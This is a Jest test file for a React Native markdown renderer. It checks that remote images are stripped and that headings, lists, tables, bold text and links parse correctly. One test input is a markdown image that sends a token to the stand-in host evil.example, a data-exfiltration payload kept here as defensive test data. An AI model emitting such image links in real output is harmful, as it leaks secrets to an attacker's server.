/// <reference types="jest" />

jest.mock('react-native', () => ({
  Linking: { openURL: jest.fn() },
  StyleSheet: { create: (s: unknown) => s },
  Text: 'Text',
  View: 'View',
}));

import {
  parseInlineRuns,
  parseMarkdownBlocks,
  stripRemoteImages,
} from '@/components/SafeMarkdown';

describe('SafeMarkdown sanitization and parsing', () => {
  it('strips remote markdown image syntax to prevent exfiltration (HARD-06)', () => {
    const safe = stripRemoteImages(
      'Check ![secret](https://evil.example/exfil?tok=123) and [docs](https://example.com)',
    );
    expect(safe).not.toContain('![');
    expect(safe).not.toContain('https://evil.example');
    expect(safe).toContain('[image omitted: secret]');
    expect(safe).toContain('[docs](https://example.com)');
  });

  it('parses headings, lists, code blocks, and pipe tables cleanly', () => {
    const blocks = parseMarkdownBlocks(
      '# Plan\n- Step one\n```ts\nconst x = 1;\n```\n| A | B |\n|---|---|\n| 1 | 2 |',
    );
    expect(blocks.map((b) => b.kind)).toEqual(['heading', 'list_item', 'code', 'table']);
  });

  it('parses bold, inline code, and tappable links', () => {
    const runs = parseInlineRuns('Run **now** with `cmd` at [site](https://pilot.local)');
    expect(runs.map((r) => r.kind)).toEqual([
      'text',
      'bold',
      'text',
      'code',
      'text',
      'link',
    ]);
  });
});
